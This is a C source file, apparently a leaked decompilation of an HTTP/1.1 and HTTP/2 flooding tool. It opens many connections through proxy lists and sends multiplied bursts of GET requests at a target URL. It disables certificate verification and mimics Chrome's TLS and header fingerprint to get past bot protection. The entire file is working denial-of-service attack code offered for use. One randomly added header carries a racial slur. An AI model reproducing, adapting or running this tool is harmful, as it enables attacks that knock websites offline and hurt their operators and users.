// DECOMPILED AND LEAKED BY @m85xploitGOD/@goflooder/@m85301

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <signal.h>
#include <assert.h>
#include <time.h>
#include <alloca.h>
#include <getopt.h>
#include <sys/epoll.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <sys/prctl.h>
#include <openssl/ssl.h>
#include <nghttp2/nghttp2.h>

typedef enum {
    BROTLI_DECODER_RESULT_ERROR = 0,
    BROTLI_DECODER_RESULT_SUCCESS = 1,
    BROTLI_DECODER_RESULT_NEEDS_MORE_OUTPUT = 2
} BrotliDecoderResult;
extern BrotliDecoderResult BrotliDecoderDecompress(size_t encoded_size,
                                                   const uint8_t *encoded_buffer,
                                                   size_t *decoded_size,
                                                   uint8_t *decoded_buffer);

extern int SSL_CTX_add_cert_compression_alg(SSL_CTX *ctx, uint16_t alg,
                                            char *(*compress)(SSL *, const unsigned char *, size_t, unsigned char **, size_t *),
                                            int (*decompress)(SSL *, unsigned char **, size_t *, const unsigned char *, size_t))
    __attribute__((weak));

static struct cfg {
    char   scheme[8];        
    char   host[0x40];       
    char   path[0xc0];       
    char   pad[0xbc];        
    int    port;             
    int    connections;      
    double rate;             
    int    threads;          
    int    multiplier;       
    int    sleep_sec;        
    int    proxy_count;      
    struct sockaddr_in **proxies; 
} g_cfg;

static char      g_cookie[0x100];  
static void     *g_buf;            
static SSL_CTX  *g_ssl_ctx;        

typedef struct conn {
    int      efd;          
    int      fd;           
    int      dead;         
    int      tls_state;    
    int      h2_state;     
    long     created;      
    long     last_send;    
    char    *sni;          
    uint32_t stream_id;    
    uint32_t req_count;    
    SSL     *ssl;          
    nghttp2_hd_deflater *deflater; 
    void   (*callback)(struct conn *, int, long); 
    struct sockaddr_in *sa;
} conn_t;

static long now_us(void)
{
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (long)ts.tv_sec * 1000000L + ts.tv_nsec / 1000L;
}

static void fd_modify(conn_t *c, int op, int events)
{
    struct epoll_event ev;
    memset(&ev, 0, sizeof(ev));
    ev.events = events | EPOLLRDHUP;
    ev.data.ptr = c;
    if (epoll_ctl(c->efd, op, c->fd, &ev) != 0)
        assert(!"epoll_ctl(conn->efd, op, conn->fd, &ev) == 0");
}

static int conn_recv(conn_t *c, void *buf, int len)
{
    if (c->ssl)
        return SSL_read(c->ssl, buf, len);
    return recv(c->fd, buf, len, 0);
}

static int conn_send(conn_t *c, const void *buf, int len)
{
    if (c->ssl)
        return SSL_write(c->ssl, buf, len);
    return send(c->fd, buf, len, 0);
}

static void nv_init(nghttp2_nv *nv, char *name, char *value)
{
    nv->name = (uint8_t *)name;
    nv->namelen = strlen(name);
    nv->value = (uint8_t *)value;
    nv->valuelen = strlen(value);
    nv->flags = NGHTTP2_NV_FLAG_NO_COPY_NAME | NGHTTP2_NV_FLAG_NO_COPY_VALUE;
}

static size_t hpack_encode(nghttp2_hd_deflater *deflater, nghttp2_nv *nva,
                           size_t nvlen, uint8_t **out)
{
    size_t buflen = nghttp2_hd_deflate_bound(deflater, nva, nvlen);
    uint8_t *buf = malloc(buflen);
    if (!buf) {
        fwrite("Memory allocation failed\n", 1, sizeof("Memory allocation failed\n") - 1, stderr);
        exit(1);
    }
    ssize_t r = nghttp2_hd_deflate_hd(deflater, buf, buflen, nva, nvlen);
    if (r < 0) {
        fprintf(stderr, "nghttp2_hd_deflate_hd() failed with error: %s\n",
                nghttp2_strerror((int)r));
        free(buf);
        exit(1);
    }
    *out = buf;
    return (size_t)r;
}

static const char H1_TEMPLATE[] =
    "GET %s HTTP/1.1\r\n"
    "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7\r\n"
    "Accept-Encoding: gzip, deflate, br, zstd\r\n"
    "Accept-Language: ru-RU,ru;q=0.9,en-US;q=0.8,en;q=0.7\r\n"
    "Cache-Control: max-age=0\r\n"
    "Connection: keep-alive\r\n"
    "Host: %s\r\n"
    "Sec-Fetch-Dest: document\r\n"
    "Sec-Fetch-Mode: navigate\r\n"
    "Sec-Fetch-Site: none\r\n"
    "Sec-Fetch-User: ?1\r\n"
    "Upgrade-Insecure-Requests: 1\r\n"
    "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36\r\n"
    "sec-ch-ua: \"Google Chrome\";v=\"131\", \"Chromium\";v=\"131\", \"Not_A Brand\";v=\"24\"\r\n"
    "sec-ch-ua-mobile: ?0\r\n"
    "sec-ch-ua-platform: \"Windows\"\r\n"
    "\r\n";

static void h2_setup(conn_t *c, int events, long now);

static void h1_send(conn_t *c, int events, long now)
{
    char req[0x493f0];                       
    sprintf(req, H1_TEMPLATE, g_cfg.path, g_cfg.host);

    if (events & EPOLLOUT) {
        double interval = 1000000.0 / g_cfg.rate;
        long t = now_us();
        if ((double)(t - c->last_send) < interval)
            return;                          

        srand((unsigned)now_us());
        for (int i = 0; i < g_cfg.multiplier; i++) {
            conn_send(c, req, (int)strlen(req));
            c->last_send = now_us();
        }
    }
}

static void h2_setup(conn_t *c, int events, long now)
{
    uint8_t buf[0x1000];

    if (c->h2_state == 3)
        goto flood;

    
    c->h2_state = 3;
    int rv = nghttp2_hd_deflate_new(&c->deflater, 0x1000);
    if (rv != 0) {
        fprintf(stderr, "nghttp2_hd_deflate_init failed with error: %s\n",
                nghttp2_strerror(rv));
        exit(1);
    }

    memset(buf, 0, 0x100);
    memcpy(buf, "PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n", 24);
    size_t off = 24;

    
    uint8_t settings[24];
    size_t nset = 0;
    const struct { uint16_t id; uint32_t val; } kv[] = {
        { 1, 0x10000 },   
        { 2, 0 },         
        { 4, 0x600000 },  
        { 6, 0x40000 },   
    };
    for (size_t i = 0; i < 4; i++) {
        uint16_t id = htons(kv[i].id);
        uint32_t v  = htonl(kv[i].val);
        memcpy(settings + nset, &id, 2);
        memcpy(settings + nset + 2, &v, 4);
        nset += 6;
    }

    
    uint32_t hdr = htonl((uint32_t)((nset << 8) | 4));   
    uint8_t fhdr[9];
    memcpy(fhdr, &hdr, 4);
    fhdr[4] = 0;                                          
    uint32_t sid0 = htonl(0);
    memcpy(fhdr + 5, &sid0, 4);
    memcpy(buf + off, fhdr, 9);          off += 9;
    memcpy(buf + off, settings, nset);   off += nset;

    
    hdr = htonl((4u << 8) | 8);           
    memcpy(fhdr, &hdr, 4);
    fhdr[4] = 0;
    memcpy(fhdr + 5, &sid0, 4);
    uint32_t inc = htonl(0xef0001);
    memcpy(buf + off, fhdr, 9);          off += 9;
    memcpy(buf + off, &inc, 4);          off += 4;

    if (conn_send(c, buf, (int)off) <= 0)
        puts("some do crrazyn");          

    fd_modify(c, EPOLL_CTL_MOD, 0x40000004);   
    return;

flood:
    
    {
        double interval = 1000000.0 / g_cfg.rate;
        long t = now_us();
        if ((double)(t - c->last_send) < interval)
            return;

        srand((unsigned)now_us());
        memset(g_buf, 0, 8);

        size_t g_off = 0;

        for (int r = 0; r < g_cfg.multiplier; r++) {
            
            uint8_t fbuf[0xfa0];                       
            memset(fbuf + 5, 0, 0xf9b);
            fbuf[0] = 0x80;                            
            fbuf[1] = 0; fbuf[2] = 0; fbuf[3] = 0;
            fbuf[4] = 0xff;                            

            
            nghttp2_nv nva[22];
            int nvlen = 0;
#define NV(n, v) nv_init(&nva[nvlen++], (n), (v))
            NV(":method",            "GET");
            NV(":authority",         g_cfg.host);
            NV(":scheme",            "https");
            NV(":path",              g_cfg.path);
            NV("sec-ch-ua",          "\"Google Chrome\";v=\"131\", \"Chromium\";v=\"131\", \"Not_A Brand\";v=\"24\"");
            NV("sec-ch-ua-mobile",   "?0");
            NV("sec-ch-ua-platform", "\"Linux\"");
            NV("upgrade-insecure-requests", "1");
            NV("user-agent",  "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36");
            NV("accept",      "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7");
            NV("sec-fetch-site",  "none");
            NV("sec-fetch-mode",  "navigate");
            NV("sec-fetch-user",  "?1");
            NV("sec-fetch-dest",  "document");
            NV("accept-encoding", "gzip, deflate, br, zstd");
            NV("accept-language", "en-US,en;q=0.9");
            NV("priority",        "u=0, i");
            if (strlen(g_cookie) > 4)
                NV("cookie", g_cookie);
            
            if (rand() % 100 <= 0x31)
                NV("w-ssl-no",   "?0");
            if (rand() % 100 <= 0x31)
                NV("t-percoset-why", "?1");
            if (rand() % 100 <= 0x31)
                NV("l-source-bad", "arc=warden; Secure");
            if (rand() % 100 <= 0x31)
                NV("l-xasdw-weqwe", "nigger=warden");
#undef NV

            uint8_t *hpack = NULL;
            size_t hlen = hpack_encode(c->deflater, nva, (size_t)nvlen, &hpack);
            memcpy(fbuf + 5, hpack, hlen);
            free(hpack);

            size_t total = hlen + 5;              

            
            uint32_t hdr = htonl((uint32_t)((total << 8) | 1));
            uint32_t sid = htonl(c->stream_id * 2 + 1);
            memcpy(g_buf + g_off, &hdr, 4);
            ((uint8_t *)g_buf)[g_off + 4] = 0x25;
            memcpy(g_buf + g_off + 5, &sid, 4);
            memcpy(g_buf + g_off + 9, fbuf, total);
            g_off += 9 + total;

            c->stream_id++;
            c->req_count++;
        }

        conn_send(c, g_buf, (int)g_off);
        fd_modify(c, EPOLL_CTL_MOD, 0x40000001);  
        c->last_send = now;
    }
}

static int brotli_decompress_cb(SSL *s, unsigned char **out, size_t *outlen,
                                const unsigned char *in, size_t inlen)
{
    (void)s;
    size_t decoded_size = inlen * 4 + 64;          
    uint8_t *tmp = malloc(decoded_size);
    if (!tmp)
        return 0;
    if (BrotliDecoderDecompress(inlen, in, &decoded_size, tmp) !=
        BROTLI_DECODER_RESULT_SUCCESS) {
        free(tmp);
        return 0;
    }
    *out = tmp;
    *outlen = decoded_size;
    return 1;
}

static int cert_verify_cb(X509_STORE_CTX *ctx, void *arg)
{
    

    (void)ctx; (void)arg;
    return 1;
}

static void configure_ssl(SSL *ssl)
{
    

    SSL_set_cipher_list(ssl,
        "ECDHE-ECDSA-AES128-GCM-SHA256:ECDHE-RSA-AES128-GCM-SHA256:"
        "ECDHE-ECDSA-AES256-GCM-SHA384:ECDHE-RSA-AES256-GCM-SHA384:"
        "ECDHE-ECDSA-CHACHA20-POLY1305:ECDHE-RSA-CHACHA20-POLY1305:"
        "ECDHE-RSA-AES128-SHA:ECDHE-RSA-AES256-SHA:"
        "AES128-GCM-SHA256:AES256-GCM-SHA384:"
        "AES128-SHA:AES256-SHA");
    SSL_set_options(ssl, 1);                       
    
    SSL_set_alpn_protos(ssl, (const unsigned char *)"\x02h2\x08http/1.1", 12);
    SSL_set_tlsext_host_name(ssl, g_cfg.host);     
    SSL_set1_sigalgs_list(ssl,
        "ecdsa_secp256r1_sha256:rsa_pss_rsae_sha256:rsa_pkcs1_sha256:"
        "ecdsa_secp384r1_sha384:rsa_pss_rsae_sha384:rsa_pkcs1_sha384:"
        "rsa_pss_rsae_sha512:rsa_pkcs1_sha512");
    {
        uint16_t groups[4] = { 0x11ec, 0x001d, 0x0017, 0x0018 }; 
        SSL_set1_curves(ssl, groups, 4);
    }
    SSL_set_tlsext_host_name(ssl, g_cfg.host);     
}

static void tls_connect_cb(conn_t *c, int events, long now)
{
    if (c->tls_state == 0) {
        c->tls_state = 1;
        c->ssl = SSL_new(g_ssl_ctx);
        
        SSL_set_tlsext_host_name(c->ssl, g_cfg.host);
        configure_ssl(c->ssl);
        SSL_set_fd(c->ssl, c->fd);
    }

    int r = SSL_connect(c->ssl);
    if (r == 1) {
        const unsigned char *alpn = NULL;
        unsigned int alpnlen = 0;
        SSL_get0_alpn_selected(c->ssl, &alpn, &alpnlen);
        if (alpnlen == 8 && memcmp(alpn, "http/1.1", 8) == 0) {
            c->callback  = h1_send;
            c->h2_state  = 0;
            c->tls_state = 0;
            c->callback(c, 0x40000004, now);       
        } else {
            c->callback  = h2_setup;
            c->h2_state  = 0;
            c->tls_state = 0;
            c->callback(c, 0x40000004, now);
        }
    } else {
        int err = SSL_get_error(c->ssl, r);
        if (err == SSL_ERROR_NONE || err == SSL_ERROR_WANT_READ ||
            err == SSL_ERROR_WANT_CONNECT || err == SSL_ERROR_WANT_X509_LOOKUP)
            return;
        fd_modify(c, EPOLL_CTL_MOD,
                  err == 16 ? 0x40000005 : 0x40000001);
    }
}

static void connect_cb(conn_t *c, int events, long now)
{
    char buf[0x200];

    if (events & EPOLLOUT) {
        if (c->tls_state == 0) {
            c->tls_state = 1;
            memset(buf, 0, 0x200);
            int len = sprintf(buf,
                "CONNECT %s:%d HTTP/1.1\r\n"
                "Host: %s:%d\r\n"
                "Connection: keep-alive\r\n"
                "User-Agent: Mozilla/5.0 (Windows NT 10.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/117.0.0.0 Safari/537.36\r\n\r\n",
                g_cfg.host, g_cfg.port, g_cfg.host, g_cfg.port);
            conn_send(c, buf, len);
            fd_modify(c, EPOLL_CTL_MOD, 0x40000001);   
        }
    }

    if (events & EPOLLIN) {
        conn_recv(c, buf, 0x100);                      

        if (strcmp(g_cfg.scheme, "https") == 0) {
            c->callback  = tls_connect_cb;
            c->tls_state = 0;
            tls_connect_cb(c, 0x40000004, now);
        } else {
            c->callback  = h2_setup;
            c->h2_state  = 0;
            c->tls_state = 0;
            h2_setup(c, 0x40000004, now);
        }
        c->last_send = now + 1000000;                  
    }
}

static void connect_one(int epfd, struct sockaddr_in *sa, conn_t *c, long now)
{
    if (c->fd != 0) {
        if (c->deflater)
            nghttp2_hd_deflate_del(c->deflater);
        if (c->ssl)
            SSL_free(c->ssl);                          
        close(c->fd);
    }
    memset(c, 0, 0x58);
    c->efd = epfd;
    c->fd = socket(AF_INET, SOCK_STREAM | SOCK_NONBLOCK, 0);
    if (c->fd <= 0)
        exit(0);
    c->created = now;
    c->sa     = sa;

    if (connect(c->fd, (struct sockaddr *)sa, sizeof(*sa)) == -1) {
        if (errno != EINPROGRESS)
            exit(0);
    }
    fd_modify(c, EPOLL_CTL_ADD, 0x40000004);           
}

static struct sockaddr_in *random_proxy(void)
{
    return g_cfg.proxies[rand() % g_cfg.proxy_count];
}

static void worker(void)
{
    signal(SIGPIPE, SIG_IGN);

    int epfd = epoll_create1(0);

    
    SSL_CTX_set_options(g_ssl_ctx, 0x301);             
    SSL_CTX_set_session_cache_mode(g_ssl_ctx, SSL_SESS_CACHE_CLIENT);
    
    SSL_CTX_set_cert_verify_callback(g_ssl_ctx, cert_verify_cb, NULL);
    SSL_CTX_add_cert_compression_alg(g_ssl_ctx, 2 , NULL,
                                     brotli_decompress_cb);

    conn_t **conns = malloc(sizeof(conn_t *) * g_cfg.connections);
    memset(conns, 0, sizeof(conn_t *) * g_cfg.connections);

    int    conn_count = 0;
    int    burst      = 2000;                          
    long   now        = now_us();

    
    for (int j = 0; j < burst && conn_count < g_cfg.connections; j++) {
        struct sockaddr_in *sa = random_proxy();
        conn_t *c = malloc(sizeof(conn_t));            
        conns[conn_count++] = c;
        memset(c, 0, sizeof(*c));                      
        connect_one(epfd, sa, c, now);
    }

    
    for (;;) {
        now = now_us();

        for (int i = 0; i < conn_count; i++) {
            conn_t *c = conns[i];
            if (c->fd == 0)
                continue;

            
            if (c->callback == h2_setup) {
                double elapsed = (double)(now - c->last_send);
                if (elapsed >= 1000000.0 / g_cfg.rate)
                    fd_modify(c, EPOLL_CTL_MOD, 0x80000005); 
            }

            if (c->callback != NULL)
                continue;                              

            
            if ((long)(now - c->created) <= 0x493df)
                continue;
            {
                struct sockaddr_in *sa = random_proxy();
                connect_one(epfd, sa, c, now);
            }
        }

        int timeout = (int)(500.0 / g_cfg.rate);       
        struct epoll_event *events =
            alloca(sizeof(struct epoll_event) * (g_cfg.connections > 0 ? g_cfg.connections : 1));
        int n = epoll_wait(epfd, events, g_cfg.connections, timeout);
        for (int i = 0; i < n; i++) {
            conn_t *c = (conn_t *)events[i].data.ptr;
            uint32_t e = events[i].events;

            if ((e & EPOLLHUP) || (e & EPOLLERR) || (e & EPOLLRDHUP)) {
                fd_modify(c, EPOLL_CTL_DEL, 0);
                connect_one(epfd, random_proxy(), c, now);
                continue;
            }

            if (c->dead == 0) {                        
                if (c->callback == NULL) {
                    c->tls_state = 0;
                    c->callback  = connect_cb;
                }
                c->callback(c, (int)e, now);
            } else {
                fd_modify(c, EPOLL_CTL_DEL, 0);
                connect_one(epfd, random_proxy(), c, now);
            }
        }
    }
}

static void url_copy(char *dst, size_t cap, const char *src, size_t len)
{
    if (len >= cap)
        len = cap - 1;
    memcpy(dst, src, len);
    dst[len] = '\0';
}

static int parse_url(const char *url)
{
    const char *p = url;

    
    const char *colon = strstr(p, "://");
    if (!colon)
        return 1;
    url_copy(g_cfg.scheme, sizeof(g_cfg.scheme), p,
             (size_t)(colon - p));
    p = colon + 3;

    
    const char *at = strrchr(p, '@');
    if (at)
        p = at + 1;

    
    const char *slash = strchr(p, '/');
    const char *pend  = slash ? slash : p + strlen(p);
    const char *auth  = p;

    
    g_cfg.port = (strcmp(g_cfg.scheme, "http") == 0) ? 80 : 443;
    const char *pcolon = NULL;
    for (const char *q = auth; q < pend; q++) {
        if (*q == ':') {
            const char *r = q + 1;
            int ok = 1;
            for (; r < pend; r++) {
                if (*r < '0' || *r > '9') { ok = 0; break; }
            }
            if (ok) { pcolon = q; break; }
        }
    }
    if (pcolon) {
        url_copy(g_cfg.host, sizeof(g_cfg.host), auth,
                 (size_t)(pcolon - auth));
        char portbuf[16];
        url_copy(portbuf, sizeof(portbuf), pcolon + 1,
                 (size_t)(pend - (pcolon + 1)));
        g_cfg.port = atoi(portbuf);
    } else {
        url_copy(g_cfg.host, sizeof(g_cfg.host), auth,
                 (size_t)(pend - auth));
    }

    
    if (slash) {
        url_copy(g_cfg.path, sizeof(g_cfg.path), slash,
                 (size_t)(strlen(slash)));
    } else {
        strcpy(g_cfg.path, "/");
    }
    return 0;
}

int main(int argc, char **argv)
{
    memset(&g_cfg, 0, sizeof(g_cfg));

    
    static struct option longopts[] = {
        { "url",         required_argument, NULL, 'u' },
        { "sleep",       required_argument, NULL, 's' },
        { "multiplier",  required_argument, NULL, 'm' },
        { "threads",     required_argument, NULL, 't' },
        { "rate",        required_argument, NULL, 'r' },
        { "proxy",       required_argument, NULL, '0' },
        { "connections", required_argument, NULL, 'n' },
        { "cookie",      required_argument, NULL, 'x' },
        { NULL, 0, NULL, 0 }
    };

    int c;
    while ((c = getopt_long(argc, argv, "u:s:m:t:r:0:n:x:", longopts, NULL)) != -1) {
        switch (c) {
        case 'u':                                       
            parse_url(optarg);
            break;
        case 's':                                       
            g_cfg.sleep_sec = atoi(optarg);
            break;
        case 'm':                                       
            g_cfg.multiplier = atoi(optarg);
            break;
        case 't':                                       
            g_cfg.threads = atoi(optarg);
            break;
        case 'r':                                       
            g_cfg.rate = strtod(optarg, NULL);
            break;
        case '0': {                                     
            FILE *f = fopen(optarg, "r");
            if (!f) {
                
                g_cfg.proxies = realloc(g_cfg.proxies, (g_cfg.proxy_count + 1) * 8);
                g_cfg.proxies[g_cfg.proxy_count] = malloc(16);
                memset(g_cfg.proxies[g_cfg.proxy_count], 0, 16);
                g_cfg.proxies[g_cfg.proxy_count]->sin_family = AF_INET;
                char *ip = strtok(optarg, ":");
                char *port = strtok(NULL, ":");
                g_cfg.proxies[g_cfg.proxy_count]->sin_addr.s_addr = inet_addr(ip);
                g_cfg.proxies[g_cfg.proxy_count]->sin_port = htons((uint16_t)atoi(port));
                g_cfg.proxy_count++;
                break;
            }
            char line[100];
            while (fgets(line, sizeof(line), f)) {
                g_cfg.proxies = realloc(g_cfg.proxies, (g_cfg.proxy_count + 1) * 8);
                g_cfg.proxies[g_cfg.proxy_count] = malloc(16);
                memset(g_cfg.proxies[g_cfg.proxy_count], 0, 16);
                g_cfg.proxies[g_cfg.proxy_count]->sin_family = AF_INET;
                char *ip = strtok(line, ":");
                char *port = strtok(NULL, ":");
                g_cfg.proxies[g_cfg.proxy_count]->sin_addr.s_addr = inet_addr(ip);
                g_cfg.proxies[g_cfg.proxy_count]->sin_port = htons((uint16_t)atoi(port));
                g_cfg.proxy_count++;
            }
            break;
        }
        case 'n':                                       
            g_cfg.connections = atoi(optarg);
            break;
        case 'x':                                       
            strcpy(g_cookie, optarg);
            break;
        default:
            break;
        }
    }

    puts("Ebalai");                                     
    printf("Host: %s\n", g_cfg.host);
    printf("Cookie: %s\n", strlen(g_cookie) > 4 ? g_cookie : "None");

    g_buf = malloc((size_t)g_cfg.multiplier * 4000);

    g_ssl_ctx = SSL_CTX_new(SSLv23_client_method());    
    

    SSL_CTX_set_options(g_ssl_ctx,
        SSL_OP_NO_SSLv2 | SSL_OP_NO_SSLv3 |
        SSL_OP_NO_TLSv1 | SSL_OP_NO_TLSv1_1);
    
    SSL_CTX_set_session_cache_mode(g_ssl_ctx, 1);

    for (int i = 0; i < g_cfg.threads; i++) {
        if (fork() == 0) {
            prctl(PR_SET_PDEATHSIG, 1);                 
            worker();
        }
    }

    sleep(g_cfg.sleep_sec);
    return 0;
}
